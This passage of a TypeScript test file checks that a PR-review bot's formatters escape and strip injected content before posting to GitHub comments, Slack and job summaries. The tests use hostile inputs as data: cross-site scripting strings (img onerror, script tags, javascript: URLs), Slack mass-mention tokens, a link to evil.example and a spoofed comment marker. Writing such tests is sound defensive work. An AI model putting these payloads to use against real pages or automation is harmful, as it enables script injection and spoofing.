    expect(escapeMarkdownText("a\rb")).toBe("a b");
    expect(escapeMarkdownInlineCode("a\rb")).toBe("`a b`");
    expect(sanitizeHttpUrl("javascript:alert(1)")).toBeNull();
    expect(sanitizeHttpUrl("https://github.com/a/b/pull/1")).toBe("https://github.com/a/b/pull/1");
    expect(escapeMarkdownInlineCode("a `code` b")).toBe("``a `code` b``");
    expect(escapeMarkdownText("hi @team actions/checkout@v4")).toContain("@\u200bteam");
    expect(escapeMarkdownText("hi @team actions/checkout@v4")).toContain("actions/checkout@v4");

    const sha = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
    const injectedMarker = buildCommentMarker("1111111111111111111111111111111111111111");
    const evilReview = makeReview({
      summary_ja: `<!channel> <img src=x onerror=alert(1)>\n${injectedMarker}`,
      recommended_action_ja: "[evil](https://evil.example) | `code`",
      breaking_changes: [`line1\n${injectedMarker}`],
      affected_areas: ["a`b"],
    });
    const reviewMd = formatPrReviewComment(
      sha,
      DEFAULT_GEMINI_MODEL,
      "held",
      evilReview,
      "truncated <tag>",
    );
    expect(reviewMd).not.toContain("<img");
    expect(reviewMd).not.toContain(injectedMarker);
    expect(reviewMd).toContain("truncated &lt;tag&gt;");
    expect(reviewMd).toContain("``a`b``");
    expect(reviewMd.endsWith(buildCommentMarker(sha))).toBe(true);

    const holdMd = formatPrHoldComment(
      sha,
      `bad\n${injectedMarker}`,
      { cause_ja: "<script>x</script>", recommended_action_ja: "@all fix" },
      "model<x>",
    );
    expect(holdMd).not.toContain("<script>");
    expect(holdMd).not.toContain(injectedMarker);
    expect(holdMd).toContain("@\u200ball");
    expect(holdMd.endsWith(buildCommentMarker(sha))).toBe(true);

    const report: BatchReport = {
      repo: "marufeuille/gomameshi",
      model: DEFAULT_GEMINI_MODEL,
      dryRun: false,
      outcomes: [
        {
          prNumber: 9,
          title: "Bump pkg <!channel> | <evil>\nnext",
          url: "javascript:alert(1)",
          headSha: sha,
          category: "minor-and-patch",
          status: "merged",
          reason: "ok <!here> | line2\nline3",
          aiReview: evilReview,
        },
      ],
      mainVerification: null,
      fatalError: "boom <!everyone> | <script>",
    };
    const slack = formatSlackMessage(report);
    expect(slack).not.toContain("<!channel>");
    expect(slack).not.toContain("<!here>");
    expect(slack).not.toContain("<!everyone>");
    expect(slack).not.toContain("<img");
    expect(slack).not.toContain("javascript:");

    const summary = formatJobSummaryMarkdown(report);
    expect(summary).not.toContain("<evil>");
    expect(summary).not.toContain("<script>");
    expect(summary).not.toContain("javascript:");
    expect(summary).toContain("\\|");
  });
});

